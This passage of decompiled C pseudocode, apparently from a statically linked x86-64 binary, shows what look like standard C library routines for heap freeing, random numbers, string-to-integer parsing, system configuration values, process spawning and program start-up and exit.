    *(undefined4 *)((long)param_1 + 0x6a4) = uVar8;
    return;
  }
  uVar7 = (uint)*param_1;
  puVar14 = param_1 + 1;
  *param_1 = (ulong)(uVar7 & 0xfffffffd);
  puVar1 = puVar14 + ((uVar7 >> 3) - 2);
  do {
    puVar10 = (ulong *)*puVar14;
    if (puVar10 != (ulong *)0x0) {
      *puVar14 = 0;
      do {
        puVar3 = (ulong *)puVar10[2];
        uVar12 = puVar10[1] & 0xfffffffffffffffe;
        uVar2 = (long)puVar10 + uVar12;
        uVar4 = *(ulong *)(uVar2 + 8);
        if ((puVar10[1] & 1) == 0) {
          uVar13 = *puVar10;
          puVar9 = (ulong *)((long)puVar10 - uVar13);
          uVar5 = puVar9[2];
          uVar6 = puVar9[3];
          puVar10 = *(ulong **)(uVar5 + 0x18);
          if ((puVar10 == puVar9) && (*(ulong **)(uVar6 + 0x10) == puVar10)) {
            uVar12 = uVar12 + uVar13;
            *(ulong *)(uVar5 + 0x18) = uVar6;
            *(ulong *)(uVar6 + 0x10) = uVar5;
            goto LAB_00414588;
          }
LAB_004145bc:
          auVar15 = FUN_00414874();
LAB_004145c1:
          uVar12 = uVar12 + uVar13;
          *(long *)(auVar15._8_8_ + 0x18) = auVar15._0_8_;
          *(long *)(auVar15._0_8_ + 0x10) = auVar15._8_8_;
LAB_004145cc:
          uVar2 = param_1[0x10];
          param_1[0x10] = (ulong)puVar10;
          *(ulong *)((long)puVar10 + uVar12) = uVar12;
          puVar10[1] = uVar12 | 1;
          *(ulong **)(uVar2 + 0x18) = puVar10;
          puVar10[2] = uVar2;
          puVar10[3] = (ulong)(param_1 + 0xe);
        }
        else {
LAB_00414588:
          uVar13 = uVar4 & 0xfffffffffffffffc;
          if (uVar2 != param_1[0xc]) {
            uVar7 = *(uint *)(uVar2 + 8 + uVar13);
            *(ulong *)(uVar2 + 8) = uVar13;
            if ((uVar7 & 1) == 0) {
              auVar15._8_8_ = *(long *)(uVar2 + 0x10);
              auVar15._0_8_ = *(long *)(uVar2 + 0x18);
              uVar4 = *(ulong *)(*(long *)(uVar2 + 0x10) + 0x18);
              if ((uVar4 != uVar2) || (*(ulong *)(*(long *)(uVar2 + 0x18) + 0x10) != uVar4))
              goto LAB_004145bc;
              goto LAB_004145c1;
            }
            goto LAB_004145cc;
          }
          puVar10[1] = uVar12 + uVar13 | 1;
          param_1[0xc] = (ulong)puVar10;
        }
        puVar10 = puVar3;
      } while (puVar3 != (ulong *)0x0);
    }
    if (puVar14 == puVar1) {
      return;
    }
    puVar14 = puVar14 + 1;
  } while( true );
}



void FUN_00414693(undefined8 *param_1)

{
  undefined8 *puVar1;
  long lVar2;
  uint uVar3;
  ulong uVar4;
  undefined8 *puVar5;
  long lVar6;
  ulong uVar7;
  undefined8 *puVar8;
  ulong uVar9;
  undefined1 auVar10 [16];
  undefined1 auStack_28 [32];
  
  if (param_1 == (undefined8 *)0x0) {
    return;
  }
  FUN_0040fede(auStack_28,FUN_0041082d,&DAT_00528b60);
  FUN_00410a11(&DAT_00528b60);
  uVar4 = param_1[-1];
  puVar8 = param_1 + -2;
  uVar7 = uVar4 & 0xfffffffffffffffc;
  if (uVar7 <= DAT_0053ba80) {
    DAT_0053ba80 = DAT_0053ba80 | 3;
    lVar2 = (ulong)((int)((uVar4 & 0xfffffffc) >> 3) - 2) * 8;
    *param_1 = *(undefined8 *)(&DAT_0053ba88 + lVar2);
    *(undefined8 **)(&DAT_0053ba88 + lVar2) = puVar8;
    goto LAB_00414844;
  }
  if ((uVar4 & 2) != 0) {
    DAT_0053c118 = DAT_0053c118 + -1;
    DAT_0053c130 = DAT_0053c130 - (uVar7 + param_1[-2]);
    FUN_00411178((long)puVar8 - param_1[-2]);
    goto LAB_00414844;
  }
  DAT_0053ba80 = DAT_0053ba80 | 1;
  puVar1 = (undefined8 *)((long)puVar8 + uVar7);
  uVar4 = puVar1[1];
  if ((*(byte *)(param_1 + -1) & 1) == 0) {
    uVar9 = param_1[-2];
    puVar5 = (undefined8 *)((long)puVar8 - uVar9);
    lVar2 = puVar5[2];
    lVar6 = puVar5[3];
    puVar8 = *(undefined8 **)(lVar2 + 0x18);
    if ((puVar8 == puVar5) && (*(undefined8 **)(lVar6 + 0x10) == puVar8)) {
      uVar7 = uVar7 + uVar9;
      *(long *)(lVar2 + 0x18) = lVar6;
      *(long *)(lVar6 + 0x10) = lVar2;
      goto LAB_00414755;
    }
LAB_0041478c:
    auVar10 = FUN_00414874();
LAB_00414791:
    *(long *)(lVar6 + 0x18) = auVar10._0_8_;
    *(long *)(auVar10._0_8_ + 0x10) = lVar6;
    uVar7 = auVar10._8_8_ + uVar9;
LAB_0041479c:
    puVar8[3] = &DAT_0053baf0;
    *(ulong *)((long)puVar8 + uVar7) = uVar7;
    puVar8[2] = DAT_0053bb00;
    DAT_0053bb00[3] = puVar8;
    DAT_0053bb00 = puVar8;
    puVar8[1] = uVar7 | 1;
  }
  else {
LAB_00414755:
    uVar9 = uVar4 & 0xfffffffffffffffc;
    if (puVar1 != DAT_0053bae0) {
      uVar3 = *(uint *)((long)puVar1 + uVar9 + 8);
      puVar1[1] = uVar9;
      if ((uVar3 & 1) == 0) {
        lVar6 = puVar1[2];
        auVar10._8_8_ = uVar7;
        auVar10._0_8_ = puVar1[3];
        if ((*(undefined8 **)(lVar6 + 0x18) != puVar1) ||
           (*(undefined8 **)(puVar1[3] + 0x10) != *(undefined8 **)(lVar6 + 0x18)))
        goto LAB_0041478c;
        goto LAB_00414791;
      }
      goto LAB_0041479c;
    }
    uVar7 = uVar7 + uVar9;
    puVar8[1] = uVar7 | 1;
    DAT_0053bae0 = puVar8;
  }
  if (0x1ffff < uVar7) {
    if ((DAT_0053ba80 & 2) != 0) {
      FUN_004144f9(&DAT_0053ba80);
    }
    if (DAT_0053c100 <= (DAT_0053bae0[1] & 0xfffffffffffffffc)) {
      FUN_00414460(DAT_0053c108,&DAT_0053ba80);
    }
  }
LAB_00414844:
  FUN_0040ff83(auStack_28,1);
  return;
}



void FUN_00414857(undefined8 param_1)

{
  FUN_004144f9(&DAT_0053ba80);
  FUN_00414460(param_1,&DAT_0053ba80);
  return;
}



void FUN_00414874(void)

{
  int iVar1;
  undefined8 local_128;
  undefined8 auStack_120 [16];
  undefined4 local_a0;
  undefined8 local_88 [16];
  
  FUN_00410a11(&DAT_00528ba0);
  iVar1 = 0x10;
  while (iVar1 = iVar1 + -1, -1 < iVar1) {
    local_88[iVar1] = 0;
  }
  iVar1 = FUN_00413a64(local_88,6);
  if (iVar1 == 0) {
    FUN_0041169c(1,local_88,0);
  }
  if (DAT_0052f3a0 != 0) goto LAB_004148f9;
  DAT_0052f3a0 = 1;
  while( true ) {
    FUN_0041082d(&DAT_00528ba0);
    FUN_0040e241(6);
    FUN_00410a11(&DAT_00528ba0);
LAB_004148f9:
    if (DAT_0052f3a0 != 1) break;
    DAT_0052f3a0 = 2;
    FUN_00412ec0(&local_128,0,0x98);
    iVar1 = 0x10;
    local_128 = 0;
    while (iVar1 = iVar1 + -1, -1 < iVar1) {
      auStack_120[iVar1] = 0xffffffffffffffff;
    }
    local_a0 = 0;
    FUN_0040df90(6,&local_128,0);
  }
  if (DAT_0052f3a0 != 2) {
    if (DAT_0052f3a0 == 3) {
      DAT_0052f3a0 = 4;
      FUN_00410ea8(0x7f);
    }
    do {
                    // WARNING: Do nothing block with infinite loop
    } while( true );
  }
  do {
                    // WARNING: Do nothing block with infinite loop
  } while( true );
}



void FUN_00414988(void)

{
  FUN_00414994();
  return;
}



long FUN_00414994(void)

{
  undefined1 auStack_38 [44];
  int local_c;
  
  FUN_0040fede(auStack_38,FUN_0041082d,&DAT_00528be0);
  FUN_00410a11(&DAT_00528be0);
  FUN_00414b9c(&PTR_DAT_00528c20,&local_c);
  FUN_0040ff83(auStack_38,1);
  return (long)local_c;
}



void FUN_00414aac(undefined4 param_1)

{
  undefined1 auStack_38 [40];
  
  FUN_0040fede(auStack_38,FUN_0041082d,&DAT_00528be0);
  FUN_00410a11(&DAT_00528be0);
  FUN_00414bf6(param_1,&PTR_DAT_00528c20);
  FUN_0040ff83(auStack_38,1);
  return;
}



undefined1  [16] FUN_00414af4(int *param_1,long *param_2)

{
  int iVar1;
  int iVar2;
  int iVar3;
  long lVar4;
  undefined4 *puVar5;
  undefined8 uVar6;
  uint uVar7;
  int *piVar8;
  undefined1 auVar9 [16];
  undefined8 uStack_8;
  
  piVar8 = param_1 + 1;
  lVar4 = param_2[2];
  if ((int)param_2[3] == 0) {
    *(undefined4 *)(lVar4 + -4) = 0;
  }
  else {
    *(int *)(lVar4 + -4) = (int)param_2[3] + (int)(param_2[1] - lVar4 >> 2) * 5;
  }
  uVar7 = *param_1 % 5;
  if (uVar7 < 5) {
    *(uint *)(param_2 + 3) = uVar7;
    iVar1 = *(int *)(&DAT_0041e9b4 + (long)(int)uVar7 * 4);
    iVar2 = *(int *)(&DAT_0041e9a0 + (long)(int)uVar7 * 4);
    *(int *)((long)param_2 + 0x1c) = iVar1;
    *(int *)(param_2 + 4) = iVar2;
    if (uVar7 != 0) {
      iVar3 = *param_1;
      param_2[1] = (long)(piVar8 + iVar3 / 5);
      *param_2 = (long)(piVar8 + (iVar3 / 5 + iVar2) % iVar1);
    }
    param_2[2] = (long)piVar8;
    param_2[5] = (long)(piVar8 + iVar1);
    uVar6 = 0;
  }
  else {
    puVar5 = (undefined4 *)FUN_0040c803();
    *puVar5 = 0x16;
    uVar6 = 0xffffffff;
  }
  auVar9._8_8_ = uStack_8;
  auVar9._0_8_ = uVar6;
  return auVar9;
}



undefined8 FUN_00414b9c(ulong *param_1,uint *param_2)

{
  uint *puVar1;
  int *piVar2;
  uint *puVar3;
  uint uVar4;
  uint *puVar5;
  uint *puVar6;
  uint *puVar7;
  
  puVar1 = (uint *)param_1[2];
  if ((int)param_1[3] == 0) {
    uVar4 = *puVar1 * 0x41c64e6d + 0x3039 & 0x7fffffff;
    *puVar1 = uVar4;
    *param_2 = uVar4;
  }
  else {
    puVar5 = (uint *)*param_1;
    piVar2 = (int *)param_1[1];
    puVar3 = (uint *)param_1[5];
    *puVar5 = *puVar5 + *piVar2;
    puVar6 = puVar5 + 1;
    *param_2 = *puVar5 >> 1;
    puVar5 = (uint *)(piVar2 + 1);
    puVar7 = puVar1;
    if ((puVar6 < puVar3) && (puVar7 = puVar6, puVar3 <= puVar5)) {
      puVar5 = puVar1;
    }
    *param_1 = (ulong)puVar7;
    param_1[1] = (ulong)puVar5;
  }
  return 0;
}



undefined8 FUN_00414bf6(uint param_1,long *param_2)

{
  uint uVar1;
  uint *puVar2;
  undefined8 uVar3;
  uint *puVar4;
  ulong uVar5;
  int iVar6;
  long lVar7;
  undefined1 local_14 [4];
  
  uVar3 = 0xffffffff;
  uVar1 = *(uint *)(param_2 + 3);
  if (uVar1 < 5) {
    puVar2 = (uint *)param_2[2];
    if (param_1 == 0) {
      param_1 = 1;
    }
    *puVar2 = param_1;
    if (uVar1 != 0) {
      iVar6 = *(int *)((long)param_2 + 0x1c);
      uVar5 = (ulong)param_1;
      puVar4 = puVar2;
      for (lVar7 = 1; lVar7 < iVar6; lVar7 = lVar7 + 1) {
        uVar5 = ((long)uVar5 % 0x1f31d) * 0x41a7 + ((long)uVar5 / 0x1f31d) * -0xb14;
        if (0x7fffffffffffffff < uVar5) {
          uVar5 = uVar5 + 0x7fffffff;
        }
        puVar4 = puVar4 + 1;
        *puVar4 = (uint)uVar5;
      }
      param_2[1] = (long)puVar2;
      iVar6 = iVar6 * 10;
      *param_2 = (long)(puVar2 + (int)param_2[4]);
      while (iVar6 = iVar6 + -1, -1 < iVar6) {
        FUN_00414b9c(param_2,local_14);
      }
    }
    uVar3 = 0;
  }
  return uVar3;
}



int FUN_00414d58(long param_1)

{
  int iVar1;
  undefined8 uVar2;
  undefined8 uVar3;
  undefined8 uVar4;
  int local_c;
  
  iVar1 = 1;
  if (param_1 != 0) {
    uVar2 = FUN_0041399c(3,1);
    uVar3 = FUN_0041399c(2,1);
    uVar4 = FUN_0041399c(0x11,0);
    iVar1 = FUN_00415a6c();
    if (iVar1 < 0) {
      FUN_0041399c(3,uVar2);
      FUN_0041399c(2,uVar3);
      FUN_0041399c(0x11,uVar4);
      iVar1 = -1;
    }
    else {
      if (iVar1 == 0) {
        FUN_0041399c(3,0);
        FUN_0041399c(2,0);
        FUN_0041399c(0x11,0);
        FUN_004150c8(&DAT_0041e9cb,&DAT_0041e9d0,&DAT_0041e9c8,param_1,0);
        FUN_00410ea8(0x7f);
      }
      FUN_0041399c(3,1);
      FUN_0041399c(2,1);
      iVar1 = FUN_00411758(iVar1,&local_c,0,0);
      if (iVar1 != -1) {
        iVar1 = local_c;
      }
      local_c = iVar1;
      FUN_0041399c(3,uVar2);
      FUN_0041399c(2,uVar3);
      FUN_0041399c(0x11,uVar4);
      iVar1 = local_c;
    }
  }
  return iVar1;
}



void FUN_00414ea8(undefined8 param_1)

{
  FUN_00414ebc(param_1,0,10);
  return;
}



void FUN_00414ebc(void)

{
  FUN_00414ed0();
  return;
}



void FUN_00414ec8(void)

{
  FUN_00414ed0();
  return;
}



ulong FUN_00414ed0(byte *param_1,undefined8 *param_2,uint param_3,uint param_4)

{
  undefined1 auVar1 [16];
  undefined1 auVar2 [16];
  byte bVar3;
  ulong uVar4;
  undefined4 *puVar5;
  byte bVar6;
  byte *pbVar7;
  byte *pbVar8;
  uint uVar9;
  ulong uVar10;
  char cVar11;
  uint uVar12;
  
  pbVar7 = param_1;
  while (bVar6 = *pbVar7, (PTR_DAT_00528d18[(long)(char)bVar6 * 2] & 0x20) != 0) {
    pbVar7 = pbVar7 + 1;
  }
  if (bVar6 == 0x2b) {
    uVar12 = 0;
  }
  else {
    uVar12 = 0;
    if (bVar6 != 0x2d) goto LAB_00414f25;
    uVar12 = 1;
  }
  pbVar7 = pbVar7 + 1;
LAB_00414f25:
  cVar11 = (char)uVar12;
  pbVar8 = pbVar7;
  uVar9 = param_3;
  if ((param_3 & 0xffffffef) == 0) {
    uVar9 = param_3 + 10;
    if (*pbVar7 == 0x30) {
      param_1 = pbVar7 + 1;
      uVar9 = param_3 + 8;
      pbVar8 = param_1;
      if ((*param_1 | 0x20) == 0x78) {
        uVar9 = uVar9 * 2;
        pbVar8 = pbVar7 + 2;
      }
    }
    if (0x10 < (int)uVar9) {
      uVar9 = 0x10;
    }
  }
  uVar10 = 0;
  if (uVar9 - 2 < 0x23) {
    auVar1._8_8_ = 0;
    auVar1._0_8_ = (long)(int)uVar9;
    auVar2 = ZEXT816(0) << 0x40 | ZEXT816(0xffffffffffffffff);
    uVar4 = SUB168(auVar2 / auVar1,0);
    while( true ) {
      cVar11 = (char)uVar12;
      bVar6 = *pbVar8 - 0x30;
      if (9 < bVar6) {
        bVar3 = *pbVar8 | 0x20;
        bVar6 = 0x28;
        if (0x60 < bVar3) {
          bVar6 = bVar3 + 0xa9;
        }
      }
      if ((int)uVar9 <= (int)(uint)bVar6) break;
      pbVar8 = pbVar8 + 1;
      param_1 = pbVar8;
      if ((uVar4 < uVar10) || (SUB161(auVar2 % auVar1,0) < bVar6 && uVar10 == uVar4)) {
        uVar12 = uVar12 & param_4;
        puVar5 = (undefined4 *)FUN_0040c803();
        uVar10 = 0xffffffffffffffff;
        *puVar5 = 0x22;
      }
      else {
        uVar10 = uVar10 * (long)(int)uVar9 + (ulong)bVar6;
      }
    }
  }
  if (param_2 != (undefined8 *)0x0) {
    *param_2 = param_1;
  }
  uVar4 = 0x8000000000000000 - (ulong)(cVar11 == '\0');
  if (uVar4 < uVar10 && param_4 != 0) {
    puVar5 = (undefined4 *)FUN_0040c803();
    *puVar5 = 0x22;
    uVar10 = uVar4;
  }
  if (cVar11 != '\0') {
    uVar10 = -uVar10;
  }
  return uVar10;
}



undefined1  [16] FUN_0041503c(ulong param_1)

{
  undefined8 *puVar1;
  undefined8 uVar2;
  undefined8 uVar3;
  undefined1 auVar4 [16];
  undefined8 uStack_50;
  undefined1 auStack_38 [40];
  
  param_1 = param_1 & 0xffffffff;
  FUN_0040fede(auStack_38,FUN_0041082d,&DAT_00528ce0);
  FUN_00410a11(&DAT_00528ce0);
  if (DAT_0052f3a8 != (code *)0x0) {
    (*DAT_0052f3a8)(param_1);
  }
  uVar3 = 1;
  FUN_0040ff83(auStack_38);
  FUN_00415524();
  FUN_00411d4a();
  FUN_00410ea8();
  puVar1 = (undefined8 *)FUN_0041987c();
  uVar2 = 0xffffffff;
  if (puVar1 != (undefined8 *)0x0) {
    puVar1[1] = param_1;
    puVar1[2] = uVar3;
    uVar2 = 0;
    *puVar1 = 2;
  }
  auVar4._8_8_ = uStack_50;
  auVar4._0_8_ = uVar2;
  return auVar4;
}



undefined1  [16] FUN_00415098(undefined8 param_1,undefined8 param_2)

{
  undefined8 *puVar1;
  undefined8 uVar2;
  undefined1 auVar3 [16];
  undefined8 uStack_18;
  
  puVar1 = (undefined8 *)FUN_0041987c();
  uVar2 = 0xffffffff;
  if (puVar1 != (undefined8 *)0x0) {
    puVar1[1] = param_1;
    puVar1[2] = param_2;
    uVar2 = 0;
    *puVar1 = 2;
  }
  auVar3._8_8_ = uStack_18;
  auVar3._0_8_ = uVar2;
  return auVar3;
}



void FUN_004150c8(undefined8 param_1,long param_2,undefined8 param_3,undefined8 param_4,
                 undefined8 param_5,undefined8 param_6)

{
  long lVar1;
  long *plVar2;
  ulong uVar3;
  long *plVar4;
  long *plVar5;
  int iVar6;
  int iVar7;
  undefined8 uStack_e0;
  uint local_d8;
  long *local_d0 [3];
  long local_b8 [4];
  undefined8 local_98;
  undefined8 local_90;
  
  local_d0[0] = (long *)&stack0x00000008;
  local_d8 = 0x10;
  iVar7 = 0;
  do {
    iVar6 = iVar7;
    iVar7 = iVar6 + 1;
    if (local_d8 < 0x30) {
      uVar3 = (ulong)local_d8;
      local_d8 = local_d8 + 8;
      plVar4 = (long *)((long)local_b8 + uVar3);
    }
    else {
      plVar4 = local_d0[0];
      local_d0[0] = local_d0[0] + 1;
    }
  } while (*plVar4 != 0);
  lVar1 = -((long)(iVar6 + 2) * 8 + 0x1eU & 0xfffffffffffffff0);
  local_d0[0] = (long *)&stack0x00000008;
  plVar4 = (long *)((long)local_d0 + lVar1);
  *plVar4 = param_2;
  local_d0[1] = local_b8;
  local_d8 = 0x10;
  plVar2 = plVar4;
  do {
    plVar2 = plVar2 + 1;
    if (local_d8 < 0x30) {
      uVar3 = (ulong)local_d8;
      local_d8 = local_d8 + 8;
      plVar5 = (long *)((long)local_d0[1] + uVar3);
    }
    else {
      plVar5 = local_d0[0];
      local_d0[0] = local_d0[0] + 1;
    }
    iVar7 = iVar7 + -1;
    *plVar2 = *plVar5;
  } while (iVar7 != 0);
  local_b8[2] = param_3;
  local_b8[3] = param_4;
  local_98 = param_5;
  local_90 = param_6;
  *(undefined8 *)((long)&uStack_e0 + lVar1) = 0x4151e5;
  FUN_00415ab0(param_1,plVar4,DAT_0052f3c0);
  return;
}



int FUN_004151e8(uint param_1)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int iVar3;
  int iVar4;
  long local_1d8 [20];
  undefined1 local_138 [128];
  undefined8 local_b8 [16];
  ulong local_38;
  long local_30;
  
  iVar3 = 0x10;
  if (param_1 == 0) {
LAB_00415372:
    iVar3 = 0;
  }
  else {
    while (iVar3 = iVar3 + -1, -1 < iVar3) {
      local_b8[iVar3] = 0;
    }
    local_38 = (ulong)param_1;
    local_30 = 0;
    iVar3 = FUN_00413a64(local_b8,0x11);
    if (-1 < iVar3) {
      iVar3 = FUN_0041169c(0,local_b8,local_138);
      if (iVar3 == 0) {
        iVar3 = FUN_00413a44(local_138,0x11);
        iVar4 = 0x10;
        if (iVar3 != 0) {
LAB_0041534d:
          iVar3 = FUN_0040f0b6(&local_38,&local_38);
LAB_00415354:
          if (iVar3 != 0) {
            return (uint)(499999999 < local_30) + (int)local_38;
          }
          goto LAB_00415372;
        }
        while (iVar4 = iVar4 + -1, -1 < iVar4) {
          local_b8[iVar4] = 0;
        }
        iVar3 = FUN_00413a64(local_b8,0x11);
        if (-1 < iVar3) {
          iVar3 = FUN_0040df90(0x11,0,local_1d8);
          if (-1 < iVar3) {
            if (local_1d8[0] != 1) {
              FUN_0041169c(2,local_138,0);
              goto LAB_0041534d;
            }
            iVar3 = FUN_0040f0b6(&local_38,&local_38);
            puVar2 = (undefined4 *)FUN_0040c803();
            uVar1 = *puVar2;
            FUN_0041169c(2,local_138,0);
            *puVar2 = uVar1;
            goto LAB_00415354;
          }
          puVar2 = (undefined4 *)FUN_0040c803();
          uVar1 = *puVar2;
          FUN_0041169c(2,local_138,0);
          *puVar2 = uVar1;
        }
      }
    }
    iVar3 = -1;
  }
  return iVar3;
}



undefined1  [16] FUN_00415388(undefined4 param_1)

{
  int iVar1;
  undefined4 *puVar2;
  long lVar3;
  undefined1 auVar4 [16];
  undefined8 uStack_8;
  
  switch(param_1) {
  case 0:
    lVar3 = 0x20000;
    break;
  case 1:
  case 0x17:
  case 0x18:
  case 0x1b:
  case 0x20:
  case 0x21:
  case 0x22:
  case 0x29:
  case 0x31:
  case 0x32:
  case 0x35:
  case 0x36:
  case 0x37:
  case 0x38:
  case 0x39:
  case 0x3a:
  case 0x3b:
  case 0x3c:
  case 0x3d:
  case 0x3e:
  case 0x3f:
  case 0x40:
  case 0x41:
  case 0x42:
  case 0x55:
  case 0x56:
  case 0x60:
  case 0x61:
  case 0x75:
  case 0x7d:
  case 0x7e:
  case 0x80:
  case 0x83:
    goto switchD_00415396_caseD_1;
  case 2:
    lVar3 = 100;
    break;
  case 3:
    lVar3 = 0x10000;
    break;
  case 4:
    iVar1 = FUN_00415c58();
    goto LAB_004153eb;
  case 5:
  case 0x6c:
    lVar3 = 0x10;
    break;
  case 6:
    lVar3 = 6;
    break;
  case 7:
  case 8:
  case 9:
  case 10:
  case 0xb:
  case 0xc:
  case 0xd:
  case 0xe:
  case 0xf:
  case 0x10:
  case 0x11:
  case 0x12:
  case 0x13:
  case 0x14:
  case 0x15:
  case 0x16:
  case 0x43:
  case 0x44:
  case 0x4d:
  case 0x4e:
  case 0x4f:
  case 0x50:
  case 0x51:
  case 0x52:
  case 0x53:
  case 0x54:
  case 0x5b:
  case 0x5c:
  case 0x5d:
  case 0x5e:
  case 0x62:
  case 99:
  case 100:
  case 0x7f:
  case 0x81:
  case 0x82:
    lVar3 = 1;
    break;
  case 0x19:
  case 0x6d:
    lVar3 = 0x14;
    break;
  case 0x1a:
  case 0x57:
  case 0x68:
  case 0x79:
  case 0x7a:
  case 0x7b:
  case 0x7c:
    lVar3 = 0x7fffffff;
    break;
  case 0x1c:
    lVar3 = 0x8000;
    break;
  case 0x1d:
  case 0x2e:
  case 0x2f:
  case 0x30:
  case 0x33:
  case 0x34:
  case 0x5f:
switchD_00415396_caseD_1d:
    lVar3 = 0x30db0;
    break;
  case 0x1e:
    iVar1 = FUN_00410ffc();
LAB_004153eb:
    lVar3 = (long)iVar1;
    break;
  case 0x1f:
  case 0x2a:
  case 0x48:
  case 0x6b:
    lVar3 = 0x20;
    break;
  case 0x23:
  case 0x45:
  case 0x46:
  case 0x47:
    lVar3 = 0x100;
    break;
  case 0x24:
  case 0x26:
    lVar3 = 99;
    break;
  case 0x25:
  case 0x2b:
  case 0x2d:
  case 0x78:
    lVar3 = 0x800;
    break;
  case 0x27:
    lVar3 = 1000;
    break;
  case 0x28:
  case 0x73:
    lVar3 = 0xff;
    break;
  case 0x2c:
  case 0x6e:
  case 0x71:
    lVar3 = 0x7fff;
    break;
  case 0x49:
  case 0x5a:
    lVar3 = 4;
    break;
  case 0x4a:
  case 0x4c:
    lVar3 = 0x400;
    break;
  case 0x4b:
    lVar3 = 0x4000;
    break;
  case 0x58:
    lVar3 = 0x1000;
    break;
  case 0x59:
    lVar3 = 500;
    break;
  case 0x65:
    lVar3 = 8;
    break;
  case 0x66:
  case 0x6f:
    lVar3 = 0x7f;
    break;
  case 0x67:
  case 0x70:
    lVar3 = -0x80;
    break;
  case 0x69:
    lVar3 = -0x80000000;
    break;
  case 0x6a:
    lVar3 = 0x40;
    break;
  case 0x72:
    lVar3 = -0x8000;
    break;
  case 0x74:
    lVar3 = 0xffffffff;
    break;
  case 0x76:
    lVar3 = 0xffff;
    break;
  case 0x77:
    lVar3 = 9;
    break;
  default:
    puVar2 = (undefined4 *)FUN_0040c803();
    *puVar2 = 0x16;
    goto switchD_00415396_caseD_1;
  case 0x95:
    iVar1 = FUN_00415a84(1,0);
    if (-1 < iVar1) goto switchD_00415396_caseD_1d;
switchD_00415396_caseD_1:
    lVar3 = -1;
  }
  auVar4._8_8_ = uStack_8;
  auVar4._0_8_ = lVar3;
  return auVar4;
}



void FUN_004154e8(uint param_1)

{
  ulong local_18;
  long local_10;
  
  local_18 = (ulong)param_1 / 1000000;
  local_10 = ((ulong)param_1 % 1000000) * 1000;
  FUN_0040f0b6(&local_18,0);
  return;
}



undefined * FUN_0041551c(void)

{
  return &DAT_0052f3b0;
}



void FUN_00415524(void)

{
  long lVar1;
  
  lVar1 = 0;
  while (lVar1 = lVar1 + -1, lVar1 != -1) {
    (*(code *)(&DAT_00520000)[lVar1])();
  }
  if (DAT_0052f3d0 != (code *)0x0) {
    (*DAT_0052f3d0)();
  }
  if (DAT_0052f3d8 != (code *)0x0) {
                    // WARNING: Could not recover jumptable at 0x00415565. Too many branches
                    // WARNING: Treating indirect jump as call
    (*DAT_0052f3d8)();
    return;
  }
  return;
}



undefined8 FUN_0041556e(undefined8 param_1,undefined4 param_2)

{
  int iVar1;
  undefined8 uStack_18;
  
  iVar1 = FUN_00410e44(param_1,1);
  if (iVar1 == -1) {
    iVar1 = FUN_004111c8("/dev/null",param_2);
    if (iVar1 != (int)param_1) {
      FUN_00414874();
    }
  }
  return uStack_18;
}



void FUN_004155a3(void)

{
  if (DAT_0052f3e0 != 0) {
    return;
  }
  DAT_0052f3e0 = 1;
  DAT_0052f3c8 = 0x1000;
  FUN_0040fb71();
  FUN_00411cd0();
  return;
}



// WARNING: Removing unreachable block (ram,0x0041577f)
// WARNING: Removing unreachable block (ram,0x00415754)
// WARNING: Removing unreachable block (ram,0x004157e9)
// WARNING: Globals starting with '_' overlap smaller symbols at the same address

void FUN_004155e6(code *param_1,int param_2,long *param_3,code *param_4,undefined8 param_5,
                 undefined8 param_6,undefined8 param_7)

{
  ulong uVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  ulong *puVar5;
  undefined4 *puVar6;
  undefined1 auStack_128 [104];
  long local_c0;
  long local_70;
  long local_60;
  long local_50;
  long local_40;
  
  _DAT_0052f3b8 = param_7;
  DAT_0052f3c0 = (ulong *)(param_3 + param_2);
  if (DAT_0052f3c0 + 1 != (ulong *)*param_3) {
    DAT_0052f3c0 = DAT_0052f3c0 + 1;
  }
  DAT_0052f3d8 = param_6;
  FUN_00412ec0(auStack_128,0,0xf0);
  puVar5 = DAT_0052f3c0;
  do {
    uVar1 = *puVar5;
    puVar5 = puVar5 + 1;
  } while (uVar1 != 0);
  for (; *puVar5 != 0; puVar5 = puVar5 + 2) {
    if (*puVar5 < 0xf) {
      FUN_00412e50(auStack_128 + *puVar5 * 0x10,puVar5,0x10);
    }
  }
  FUN_0041992c(auStack_128);
  FUN_004155a3();
  if (local_c0 == 0) {
    local_c0 = 0x1000;
  }
  DAT_0052f3c8 = local_c0;
  if (local_70 == -1) {
    iVar2 = FUN_00415ccc();
    iVar3 = FUN_00410fd4();
    if (iVar2 == iVar3) {
      iVar2 = FUN_00415ca4();
      iVar3 = FUN_00415c7c();
      if (iVar2 == iVar3) goto LAB_004156da;
    }
  }
  else {
LAB_004156da:
    if ((local_70 == -1) || ((local_70 == local_60 && (local_50 == local_40)))) goto LAB_0041572e;
  }
  FUN_0041556e(0,0x20000);
  FUN_0041556e(1,0x20002);
  FUN_0041556e(2,0x20002);
LAB_0041572e:
  PTR_DAT_00528d08 = (undefined *)*param_3;
  DAT_0052f3d0 = param_5;
  if (param_4 != (code *)0x0) {
    (*param_4)();
  }
  puVar6 = (undefined4 *)FUN_0040c803();
  *puVar6 = 0;
  puVar6 = (undefined4 *)FUN_0040c7f1();
  *puVar6 = 0;
  uVar4 = (*param_1)(param_2,param_3,DAT_0052f3c0);
  FUN_0041503c(uVar4);
  FUN_0040e363(2,&DAT_0052f420);
  return;
}



// WARNING: Removing unreachable block (ram,0x004157e9)

void FUN_004157d0(void)

{
  FUN_0040e363(2,&DAT_0052f420);
  return;
}



// WARNING: Removing unreachable block (ram,0x004158a7)
// WARNING: Removing unreachable block (ram,0x0041583a)
// WARNING: Removing unreachable block (ram,0x00415843)
// WARNING: Removing unreachable block (ram,0x0041580c)
// WARNING: Removing unreachable block (ram,0x00415868)
// WARNING: Removing unreachable block (ram,0x004158c5)

long FUN_004157f5(void)

{
  long lVar1;
  
  lVar1 = FUN_0040e34e(2);
  if (lVar1 == 0) {
    FUN_00410ab4(&DAT_0052f400,FUN_004157d0);
    lVar1 = FUN_0040e34e(2);
    if (lVar1 == 0) {
      lVar1 = FUN_00414368(1,0x110);
      if (lVar1 == 0) {
        lVar1 = FUN_0040e34e(2);
        return lVar1;
      }
      FUN_0040e363(2,lVar1);
    }
  }
  return lVar1;
}



undefined1  [16] FUN_004158d1(void)

{
  undefined *puVar1;
  undefined *puVar2;
  undefined1 auVar3 [16];
  undefined8 uStack_8;
  
  puVar1 = (undefined *)FUN_004157f5();
  puVar2 = &DAT_0053c1f8;
  if (puVar1 != &DAT_0052f420) {
    puVar2 = puVar1 + 0xa8;
  }
  auVar3._8_8_ = uStack_8;
  auVar3._0_8_ = puVar2;
  return auVar3;
}



undefined * FUN_004158f5(void)

{
